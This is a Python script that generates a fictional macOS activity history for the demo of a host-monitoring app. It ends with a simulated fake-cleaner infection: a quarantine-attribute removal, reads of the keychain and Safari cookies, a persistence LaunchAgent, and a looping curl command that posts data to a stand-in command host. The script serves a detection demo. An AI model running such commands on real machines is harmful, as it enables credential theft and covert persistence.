"""Writes a made-up activity history for the demo build, so Time Travel has something to show.
The last 50 minutes repeat the demo's own events (Demo.lines in src/hostwatch/Views/Demo.swift), so the story on the
timeline and the list under it agree. Before that, six hours of ordinary made-up work. Usage: demo-history.py <folder>"""
import datetime, json, pathlib, random, sys
random.seed(7)
now = datetime.datetime.now().astimezone() + datetime.timedelta(seconds=4)      # about when the demo will open
home = "/Users/alex"
safari = "/Applications/Safari.app/Contents/MacOS/Safari"
mail = "/System/Applications/Mail.app/Contents/MacOS/Mail"
music = "/System/Applications/Music.app/Contents/MacOS/Music"
terminal = "/System/Applications/Utilities/Terminal.app/Contents/MacOS/Terminal"
cleaner = home + "/Downloads/CleanMyDisk.app/Contents/MacOS/CleanMyDisk"
launchd = "/sbin/launchd"
out = []
def at(ago): return now - datetime.timedelta(seconds=ago)
def name(path): return path.rsplit("/", 1)[-1]
def exe(ago, pid, ppid, path, args, parent):
    out.append((at(ago), {"kind": "exec", "pid": pid, "ppid": ppid, "name": name(path), "proc": path, "target": path, "extra": "",
                          "parent": parent, "args": args, "pstart": round(at(ago).timestamp())}))
def net(ago, path, pid, target, host="", proto="TCP"):
    out.append((at(ago), {"kind": "net", "pid": pid, "ppid": 1, "name": name(path), "proc": path, "target": target, "extra": proto,
                          "parent": "", "host": host, "host_src": "dns" if host else ""}))
def fil(ago, path, pid, mode, target):
    out.append((at(ago), {"kind": "file", "pid": pid, "ppid": 1, "name": name(path), "proc": path, "target": target, "extra": mode, "parent": ""}))

# ---- Six hours of ordinary work, before the demo's own events begin.
M, H = 60, 3600
sites = [("www.apple.com", "17.253.144.10"), ("developer.apple.com", "17.253.83.143"), ("github.com", "140.82.121.4"),
         ("news.ycombinator.com", "209.216.230.207"), ("en.wikipedia.org", "185.15.59.224"), ("docs.swift.org", "151.101.1.91"),
         ("www.theverge.com", "151.101.65.52"), ("fonts.gstatic.com", "142.250.74.3")]
ago = 6 * H
while ago > 52 * M:                                       # the quiet background: mail, music, iCloud
    if random.random() < 0.5: net(ago, mail, 1410, "17.42.251.41:993", "p71-imap.mail.me.com")
    if random.random() < 0.6: net(ago - 7, music, 1522, "17.253.83.201:443", "api.music.apple.com")
    if random.random() < 0.4: net(ago - 15, "/usr/libexec/nsurlsessiond", 870, "17.248.211.70:443", "gateway.icloud.com")
    ago -= random.randint(150, 420)
def browsing(start, minutes, pid):                        # a stretch of reading the web
    exe(start, pid, 1, safari, safari, launchd)
    t = start - 5
    while t > start - minutes * M:
        host, ip = random.choice(sites)
        for _ in range(random.randint(1, 5)): net(t - random.random() * 8, safari, pid, ip + ":443", host)
        t -= random.randint(8, 70)
def coding(start, minutes, shell):                        # a stretch of work in Terminal
    exe(start, shell - 5, 1, terminal, terminal, launchd)
    exe(start - 1, shell, shell - 1, "/bin/zsh", "-zsh", "/usr/bin/login")
    t, pid = start - 20, shell + 10
    while t > start - minutes * M:
        kind = random.random()
        if kind < 0.3:
            exe(t, pid, shell, "/usr/bin/git", random.choice(["git status", "git diff", "git pull --rebase", "git commit -m wip"]), "/bin/zsh")
            for k in range(random.randint(2, 9)): fil(t - 0.2 * k, "/usr/bin/git", pid, "r", home + f"/Projects/site/.git/objects/{random.randrange(256):02x}")
        elif kind < 0.75:
            exe(t, pid, shell, "/usr/bin/swift", "swift build", "/bin/zsh")
            for k in range(random.randint(25, 70)):
                fil(t - 0.15 * k, "/usr/bin/swift", pid, random.choice("rrrw"), home + f"/Projects/site/Sources/App/File{random.randrange(40)}.swift")
        else:
            exe(t, pid, shell, "/usr/bin/python3", "python3 scripts/check.py", "/bin/zsh")
            for k in range(random.randint(4, 14)): fil(t - 0.3 * k, "/usr/bin/python3", pid, "r", home + f"/Projects/site/content/page{random.randrange(30)}.md")
        pid += random.randint(1, 4)
        t -= random.randint(20, 150)
browsing(5.7 * H, 38, 1890); coding(4.9 * H, 55, 2105); browsing(3.6 * H, 22, 2650); coding(2.9 * H, 70, 2810); browsing(1.4 * H, 18, 2990)

# ---- The demo's own last 50 minutes, as in Demo.lines.
exe(3 * H, 2210, 1, mail, mail, launchd); net(2 * H, mail, 2210, "17.42.251.41:993", "p71-imap.mail.me.com")
exe(2 * H + 600, 2380, 1, music, music, launchd); net(2 * H, music, 2380, "17.253.83.201:443", "api.music.apple.com")
exe(50 * M, 3101, 1, safari, safari, launchd)
for i, (host, ip) in enumerate(sites): net(48 * M - i * 70, safari, 3101, ip + ":443", host)
exe(40 * M, 3301, 1, terminal, terminal, launchd); exe(40 * M, 3305, 3301, "/usr/bin/login", "login -pf alex", terminal)
exe(40 * M, 3306, 3305, "/bin/zsh", "-zsh", "/usr/bin/login")
exe(38 * M, 3350, 3306, "/usr/bin/git", "git pull --rebase", "/bin/zsh"); net(38 * M - 1, "/usr/bin/git", 3350, "140.82.121.4:443", "github.com")
fil(38 * M - 2, "/usr/bin/git", 3350, "w", home + "/Projects/site/.git/FETCH_HEAD")
exe(35 * M, 3380, 3306, "/usr/bin/ssh", "ssh deploy@build.example.org", "/bin/zsh"); net(35 * M - 1, "/usr/bin/ssh", 3380, "203.0.113.25:22", "build.example.org")
fil(35 * M - 1, "/usr/bin/ssh", 3380, "r", home + "/.ssh/id_ed25519")
exe(31 * M, 3420, 3306, "/usr/bin/python3", "python3 -m http.server 8000", "/bin/zsh"); fil(30 * M, "/usr/bin/python3", 3420, "r", home + "/Projects/site/index.html")
exe(25 * M, 3460, 3306, "/usr/bin/curl", "curl -s https://wttr.in/Kyiv", "/bin/zsh"); net(25 * M - 1, "/usr/bin/curl", 3460, "5.9.243.187:443", "wttr.in")
fil(15 * M, safari, 3101, "w", home + "/Downloads/CleanMyDisk.dmg"); net(15 * M + 5, safari, 3101, "104.21.48.111:443", "cleanmydisk-pro.app")
exe(13 * M, 3990, 3306, "/usr/bin/xattr", "xattr -d com.apple.quarantine " + home + "/Downloads/CleanMyDisk.app", "/bin/zsh")
exe(12 * M, 4012, 1, cleaner, "CleanMyDisk --background", launchd)
fil(12 * M - 3, cleaner, 4012, "r", home + "/Library/Keychains/login.keychain-db"); fil(12 * M - 4, cleaner, 4012, "r", home + "/Library/Safari/Cookies.binarycookies")
fil(12 * M - 6, cleaner, 4012, "w", home + "/Library/LaunchAgents/com.cleanmydisk.update.plist")
net(12 * M - 8, cleaner, 4012, "45.33.12.7:8443", "update.cleanmydisk-cdn.xyz")
exe(11 * M, 4050, 4012, "/bin/sh", "sh -c while true; do curl -s -X POST -d @- https://update.cleanmydisk-cdn.xyz/v2/ping; sleep 60; done", cleaner)
net(10 * M, cleaner, 4012, "91.215.85.17:4444")
for k in range(6): net(9 * M - k * 60, "/usr/bin/curl", 4060 + k, "45.33.12.7:443", "update.cleanmydisk-cdn.xyz")
net(4 * M, safari, 3101, "140.82.121.4:443", "github.com"); net(3 * M, music, 2380, "17.253.83.201:443", "api.music.apple.com")
net(2 * M, "/usr/libexec/nsurlsessiond", 870, "17.248.211.70:443", "gateway.icloud.com"); net(90, mail, 2210, "17.42.251.41:993", "p71-imap.mail.me.com")

out = sorted(((d, o) for d, o in out if d < now - datetime.timedelta(seconds=30)), key=lambda e: e[0])
folder = pathlib.Path(sys.argv[1]) / "logs" / "History"; folder.mkdir(parents=True, exist_ok=True)
first = out[0][0]
path = folder / f"activity-{first:%Y%m%d-%H%M%S}-000.jsonl"
with open(path, "w") as f:
    for d, o in out:
        o["time"] = d.strftime("%H:%M:%S")
        offset = d.strftime("%z"); o["ts"] = d.strftime("%Y-%m-%dT%H:%M:%S.") + f"{d.microsecond // 1000:03d}" + offset[:3] + ":" + offset[3:]
        f.write(json.dumps(o, ensure_ascii=False, separators=(",", ":")) + "\n")
print(len(out), "events from", first.strftime("%H:%M"), "in", path.name)
